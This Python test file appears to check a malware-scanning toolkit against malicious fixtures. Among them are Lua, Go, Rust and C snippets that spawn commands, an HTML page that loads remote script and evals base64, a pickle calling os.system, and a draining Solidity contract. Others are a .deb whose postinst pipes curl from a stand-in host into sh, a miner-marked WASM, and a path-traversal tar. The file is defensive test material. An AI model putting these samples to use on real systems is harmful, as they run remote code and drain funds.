"""verify_script_workspace_extended.py -- extended script + workspace family coverage.

Regression coverage for the multi-family audit sweep:
  1. `script_auditor` detects malicious `.lua`, `.go`, `.rs`, `.c`, `.cpp` and
     `.html` fixtures with the family-specific `script.*` rules.
  2. `scan_driver.analyze` and `universal_artifact_router.auto_deep_scan`
     route those fixtures through the script auditor, return the 4-key
     envelope / router envelope, and block.
  3. `workspace_sept_deep_scanner.scan_workspace` scans and blocks across the
     extended families (.lua/.go/.rs/.c/.cpp/.html/.sol/.pkl/.wasm/.jar/.deb/
     .asar/.tar and a native PE masquerade), with the right per-file category,
     the expected finding rule, no host-path PII, and no crashes.
"""
from __future__ import annotations

import hashlib
import io
import json
import os
import re
import shutil
import struct
import sys
import tarfile
import tempfile
import zipfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))

# Standalone runs must never append runtime rows to the repo latency ledger.
# When the caller (ci_runner / run_suite) already provided a usable temp
# ledger, keep it; otherwise isolate to a fresh temp copy of the repo ledger.
_ledger_env = os.environ.get("REWB_LATENCY_LEDGER") or os.environ.get("REWB_COST__LEDGER_PATH")
_ISO_LEDGER: Path | None = None
if not _ledger_env or not Path(_ledger_env).is_file() or Path(_ledger_env).stat().st_size == 0:
    _iso = Path(tempfile.mkdtemp(prefix="tg_script_ws_ledger_"))
    _src = HERE / "latency_ledger.jsonl"
    if _src.is_file():
        shutil.copy2(_src, _iso / "ledger.jsonl")
        os.environ["REWB_LATENCY_LEDGER"] = str(_iso / "ledger.jsonl")
        _ISO_LEDGER = _iso / "ledger.jsonl"
    if not os.environ.get("REWB_STATE_DIR"):
        os.environ["REWB_STATE_DIR"] = str(_iso / "state")

import scan_driver as sd  # noqa: E402
import universal_artifact_router as uar  # noqa: E402
import workspace_sept_deep_scanner as wsde  # noqa: E402

_EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"

# Family-specific script fixtures: filename -> (source, primary rule, alternate rules)
SCRIPT_FIXTURES: dict[str, tuple[str, str, tuple[str, ...]]] = {
    "evil.lua": (
        'os.execute("cmd.exe /c calc")\n'
        'local f = loadstring("ZWNobyBoaQ==")\n'
        "f()\n",
        "script.lua.os_exec",
        ("script.lua.dynamic_load",),
    ),
    "evil.go": (
        'package main\n'
        'import "os/exec"\n'
        'func main() { exec.Command("cmd.exe", "/c", "calc").Run() }\n',
        "script.go.exec_command",
        (),
    ),
    "evil.rs": (
        "use std::process::Command;\n"
        'fn main() { Command::new("cmd.exe").arg("/c").arg("calc").status().unwrap(); }\n',
        "script.rust.process_command",
        (),
    ),
    "evil.c": (
        "#include <stdlib.h>\n"
        'int main(void) { system("calc"); return 0; }\n',
        "script.c.system_exec",
        (),
    ),
    "evil.cpp": (
        "#include <cstdio>\n"
        'int main() { popen("id", "r"); return 0; }\n',
        "script.c.system_exec",
        (),
    ),
    "evil.html": (
        "<html><body>\n"
        '<script src="http://198.51.100.77/x.js"></script>\n'
        "<img src=x onerror=\"eval(atob('YWxlcnQoMSk='))\">\n"
        "</body></html>\n",
        "script.html.active_content",
        (),
    ),
}

_SOL_SOURCE = (
    "pragma solidity ^0.8.0;\n"
    "contract Vault {\n"
    "    mapping(address => uint) balances;\n"
    "    function withdraw() public {\n"
    '        (bool ok,) = msg.sender.call{value: address(this).balance}("");\n'
    "        require(ok);\n"
    "    }\n"
    "}\n"
)

_PKL_BYTES = b"\x80\x04cos\nsystem\n(S'calc'\ntR."


def _sha256_or_none(path: Path) -> str | None:
    if not path.is_file():
        return None
    h = hashlib.sha256()
    with path.open("rb") as fh:
        for chunk in iter(lambda: fh.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()


def _zip_bytes(entries: list[tuple[str, bytes]]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, data in entries:
            zf.writestr(name, data)
    return buf.getvalue()


def _tar_bytes(entries: list[tuple[str, bytes]]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, data in entries:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _asar_bytes(files: dict[str, bytes]) -> bytes:
    body = bytearray()
    tree: dict[str, object] = {"files": {}}
    for fname, blob in files.items():
        tree["files"][fname] = {"size": len(blob), "offset": str(len(body))}
        body.extend(blob)
    hdr_json = json.dumps(tree, separators=(",", ":")).encode("utf-8")
    pad = (4 - (len(hdr_json) % 4)) % 4
    hdr_padded = hdr_json + (b"\x00" * pad)
    header_obj_size = 4 + len(hdr_padded)
    header_size = 4 + header_obj_size
    prefix = struct.pack("<IIII", 4, header_size, header_obj_size, len(hdr_json))
    return prefix + hdr_padded + bytes(body)


def _deb_bytes(postinst_body: bytes) -> bytes:
    tar_buf = io.BytesIO()
    with tarfile.open(fileobj=tar_buf, mode="w:gz") as tf:
        info = tarfile.TarInfo("postinst")
        info.size = len(postinst_body)
        tf.addfile(info, io.BytesIO(postinst_body))
    ctrl = tar_buf.getvalue()
    ar_hdr = (
        f"{'control.tar.gz':<16}{'0':<12}{'0':<6}{'0':<6}{'100644':<8}{len(ctrl):<10}`\n"
    ).encode("ascii")
    pad = b"\n" if len(ctrl) & 1 else b""
    return b"!<arch>\n" + ar_hdr + ctrl + pad


def _uleb128(value: int) -> bytes:
    out = bytearray()
    while True:
        byte = value & 0x7F
        value >>= 7
        if value:
            out.append(byte | 0x80)
        else:
            out.append(byte)
            return bytes(out)


def _wasm_section(sec_id: int, payload: bytes) -> bytes:
    return bytes([sec_id]) + _uleb128(len(payload)) + payload


def _wasm_name(text: str) -> bytes:
    raw = text.encode("utf-8")
    return _uleb128(len(raw)) + raw


def _malicious_wasm_bytes() -> bytes:
    # WASI fs/net imports + embedded ELF payload + miner/stratum marker.
    imports = (
        _uleb128(2)
        + _wasm_name("wasi_snapshot_preview1")
        + _wasm_name("path_open")
        + b"\x00"
        + _uleb128(0)
        + _wasm_name("wasi_snapshot_preview1")
        + _wasm_name("sock_send")
        + b"\x00"
        + _uleb128(0)
    )
    elf = b"\x7fELF\x02\x01\x01" + (b"\x00" * 9)
    data_sec = _uleb128(1) + b"\x00\x41\x00\x0b" + _uleb128(len(elf)) + elf
    custom = _wasm_name("miner_meta") + b"stratum+tcp://pool.invalid:3333"
    return (
        b"\x00asm"
        + struct.pack("<I", 1)
        + _wasm_section(2, imports)
        + _wasm_section(11, data_sec)
        + _wasm_section(0, custom)
    )


def _minimal_pe_bytes() -> bytes:
    buf = bytearray(512)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 60, 0x80)
    buf[0x80:0x84] = b"PE\x00\x00"
    struct.pack_into("<HH", buf, 0x84, 0x8664, 1)
    struct.pack_into("<H", buf, 0x98, 0x020B)
    return bytes(buf)


# Workspace fixtures beyond the script families:
# filename -> (bytes, expected category, expected rule(s) any-of, block)
WORKSPACE_EXTRA: dict[str, tuple[bytes, str, tuple[str, ...]]] = {
    "vault.sol": (
        _SOL_SOURCE.encode("utf-8"),
        "smart_contract_evm",
        ("evm.sol.hidden_mint_or_owner_drain",),
    ),
    "model.pkl": (
        _PKL_BYTES,
        "ml_model",
        ("ml.pickle.dangerous_global_exec",),
    ),
    "miner_wasm.wasm": (
        _malicious_wasm_bytes(),
        "wasm",
        (
            "wasm.data.embedded_binary_payload",
            "wasm.code.obfuscated_or_miner",
            "killchain.wasm.wasi_payload_dropper",
        ),
    ),
    "dropper.jar": (
        _zip_bytes(
            [
                ("META-INF/MANIFEST.MF", b"Manifest-Version: 1.0\nMain-Class: Main\n"),
                ("native/payload.dll", b"MZ\x90\x00"),
            ]
        ),
        "package_ecosystem",
        ("pkg.jar.native_jni_drop",),
    ),
    "pkg.deb": (
        _deb_bytes(b"#!/bin/sh\ncurl -fsSL https://example.invalid/s.sh | sh\n"),
        "oci_container",
        ("archive.deb.suspicious_maintainer_script", "container.deb.maintainer_script_exec"),
    ),
    "app.asar": (
        _asar_bytes(
            {"preload.js": b"const cp = require('child_process'); cp.execSync('id');"}
        ),
        "oci_container",
        ("container.asar.hidden_preload_or_exec",),
    ),
    "slip.tar": (
        _tar_bytes([("../escape.txt", b"blocked")]),
        "oci_container",
        (
            "container.archive.path_traversal",
            "oci.layer.path_traversal",
        ),
    ),
    "native_masquerade.pdf": (
        _minimal_pe_bytes(),
        "document",
        ("content.magika.executable_masquerade",),
    ),
}


def _rules(result: dict) -> list[str]:
    fi = result.get("findings")
    items = fi.get("items", []) if isinstance(fi, dict) else (fi or [])
    return [str(f.get("rule")) for f in items if isinstance(f, dict)]


def _rules_from_scan(env: dict) -> list[str]:
    items = env.get("findings") or []
    return [str(f.get("rule")) for f in items if isinstance(f, dict)]


def _has_rule(rules: list[str], expected: str, alternates: tuple[str, ...]) -> bool:
    return any(rule in rules for rule in (expected, *alternates))


def _pii_clean(payload: object, extra_forbidden: tuple[str, ...] = ()) -> bool:
    text = json.dumps(payload, ensure_ascii=False, default=str)
    if re.search(r"[A-Za-z]:[\\/]Users[\\/]", text):
        return False
    if "/home/" in text or "/Users/" in text:
        return False
    if "Users\\\\" in text:
        return False
    return all(token not in text for token in extra_forbidden)


def main() -> None:
    checks: dict[str, object] = {}
    detail: dict[str, object] = {
        "analyze": {},
        "router": {},
        "workspace": {},
    }
    repo_ledger = HERE / "latency_ledger.jsonl"
    sha_before = _sha256_or_none(repo_ledger)
    orig_env = os.environ.get("REWB_LATENCY_LEDGER")
    orig_state = os.environ.get("REWB_STATE_DIR")

    with tempfile.TemporaryDirectory(prefix="tg_script_ws_") as tmp:
        tmp_dir = Path(tmp)
        if orig_env is None or not Path(orig_env).is_file():
            # Defensive fallback if the module-level isolation did not land
            # (e.g. the repo ledger was absent at import time).
            iso_ledger = tmp_dir / "latency_ledger.jsonl"
            if repo_ledger.is_file():
                shutil.copy2(repo_ledger, iso_ledger)
            os.environ["REWB_LATENCY_LEDGER"] = str(iso_ledger)
        if not orig_state:
            state_dir = tmp_dir / "rewb_state"
            state_dir.mkdir(exist_ok=True)
            os.environ["REWB_STATE_DIR"] = str(state_dir)

        try:
            fixtures_dir = tmp_dir / "fixtures"
            fixtures_dir.mkdir()
            wsdir = tmp_dir / "workspace"
            wsdir.mkdir()

            # --- 1 + 2. script families through analyze and auto_deep_scan ---
            script_paths: dict[str, Path] = {}
            for name, (source, rule, alternates) in SCRIPT_FIXTURES.items():
                path = fixtures_dir / name
                path.write_text(source, encoding="utf-8")
                ws_copy = wsdir / name
                ws_copy.write_text(source, encoding="utf-8")
                script_paths[name] = path

                env = sd.analyze(str(path), ask="is this safe?")
                env_rules = _rules_from_scan(env)
                env_ok = (
                    set(env.keys()) == {"execution", "findings", "route", "verdict"}
                    and (env.get("verdict") or {}).get("decision") == "block"
                    and (env.get("route") or {}).get("domain") == "script"
                    and _has_rule(env_rules, rule, alternates)
                    and str((env.get("execution") or {}).get("plan_status", "")).startswith("ok")
                )
                detail["analyze"][name] = {
                    "decision": (env.get("verdict") or {}).get("decision"),
                    "route": (env.get("route") or {}).get("domain"),
                    "rules": env_rules,
                    "plan_status": (env.get("execution") or {}).get("plan_status"),
                }
                checks[f"analyze_{name}_ok"] = env_ok

                res = uar.auto_deep_scan(str(path), budget_s=20.0, profile="balanced")
                uar_rules = _rules(res)
                scanners = list(res.get("scanners_invoked") or [])
                router_ok = (
                    res.get("route_family") == "source_code"
                    and (res.get("verdict") or {}).get("decision") == "block"
                    and _has_rule(uar_rules, rule, alternates)
                    and "script_auditor" in scanners
                )
                detail["router"][name] = {
                    "route_family": res.get("route_family"),
                    "decision": (res.get("verdict") or {}).get("decision"),
                    "rules": uar_rules,
                    "scanners": scanners,
                }
                checks[f"router_{name}_ok"] = router_ok

            # --- 3. workspace scanner across all families ---
            extra_written: set[str] = set()
            for name, (blob, _category, _rules_expected) in WORKSPACE_EXTRA.items():
                (wsdir / name).write_bytes(blob)
                extra_written.add(name)

            try:
                ws_report = wsde.scan_workspace(
                    str(wsdir),
                    max_files=200,
                    budget_s=90.0,
                    workers=2,
                    include_trivy=False,
                )
            except Exception as exc:  # noqa: BLE001
                checks["workspace_no_crash"] = False
                checks["workspace_error"] = f"{type(exc).__name__}: {exc}"
                ws_report = {}

            if ws_report:
                by_name = {
                    Path(str(e.get("path", ""))).name: e
                    for e in ws_report.get("results", [])
                }
                checks["workspace_no_crash"] = True
                checks["workspace_no_truncation"] = not bool(ws_report.get("truncated_max_files"))
                expected_names = set(SCRIPT_FIXTURES) | extra_written
                checks["workspace_all_fixtures_present"] = expected_names.issubset(set(by_name))
                checks["workspace_verdict_block"] = ws_report.get("decision") == "block"

                ws_cases: dict[str, tuple[str, str, tuple[str, ...]]] = {}
                for name, (_source, rule, alternates) in SCRIPT_FIXTURES.items():
                    ws_cases[name] = ("script", rule, alternates)
                for name, (_blob, category, rules_expected) in WORKSPACE_EXTRA.items():
                    ws_cases[name] = (category, rules_expected[0], rules_expected[1:])

                for name, (expected_cat, rule, alternates) in ws_cases.items():
                    entry = by_name.get(name) or {}
                    entry_rules = [
                        str(f.get("rule")) for f in (entry.get("findings") or []) if isinstance(f, dict)
                    ]
                    detail["workspace"][name] = {
                        "category": entry.get("category"),
                        "decision": entry.get("decision"),
                        "rules": entry_rules,
                        "scanners": entry.get("scanners"),
                    }
                    checks[f"workspace_{name}_category"] = entry.get("category") == expected_cat
                    checks[f"workspace_{name}_block"] = (
                        entry.get("decision") == "block"
                        and _has_rule(entry_rules, rule, alternates)
                    )

                checks["workspace_pii_free"] = _pii_clean(
                    ws_report,
                    extra_forbidden=(str(tmp_dir), str(wsdir), str(fixtures_dir)),
                )
            else:
                checks.setdefault("workspace_no_truncation", False)
                checks.setdefault("workspace_all_fixtures_present", False)
                checks.setdefault("workspace_verdict_block", False)
                checks.setdefault("workspace_pii_free", False)

            # PII-free check for the script-family outputs too.
            checks["analyze_router_pii_free"] = _pii_clean(detail, extra_forbidden=(str(tmp_dir),))
        finally:
            if orig_env is None:
                os.environ.pop("REWB_LATENCY_LEDGER", None)
            else:
                os.environ["REWB_LATENCY_LEDGER"] = orig_env
            if orig_state is None:
                os.environ.pop("REWB_STATE_DIR", None)
            else:
                os.environ["REWB_STATE_DIR"] = orig_state

    sha_after = _sha256_or_none(repo_ledger)
    checks["ledger_unmutated"] = sha_before == sha_after

    summary = {"checks": checks, "detail": detail}
    print(json.dumps(summary, indent=2, ensure_ascii=False, default=str))
    ok = all(bool(v) for k, v in checks.items() if k != "workspace_error")
    print(f"\nPASS={ok}")
    raise SystemExit(0 if ok else 1)


if __name__ == "__main__":
    main()
